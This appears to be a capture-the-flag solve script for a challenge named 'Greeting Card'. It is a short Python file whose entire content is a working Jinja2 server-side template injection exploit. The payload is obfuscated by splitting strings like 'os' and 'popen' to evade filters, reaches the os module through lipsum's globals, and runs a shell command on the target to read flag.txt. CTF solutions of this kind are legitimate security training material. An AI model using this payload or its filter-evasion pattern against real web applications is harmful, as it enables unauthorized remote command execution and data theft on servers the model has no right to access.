#!/usr/bin/env python3
"""
Solve for 'Greeting Card'.
Usage: python3 solve.py http://TARGET:5000/
"""
import sys
import requests
import re

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5000/"

PAYLOAD = (
    "{{ (lipsum|attr('__glob'~'als__'))['o'~'s']"
    "|attr('pop'~'en')('cat ' ~ 'flag.txt')"
    "|attr('rea'~'d')() }}"
)

r = requests.get(BASE, params={"name": PAYLOAD}, timeout=10)
m = re.search(r"Hello, (.*?)! Welcome", r.text, re.S)
print(m.group(1).strip() if m else r.text)
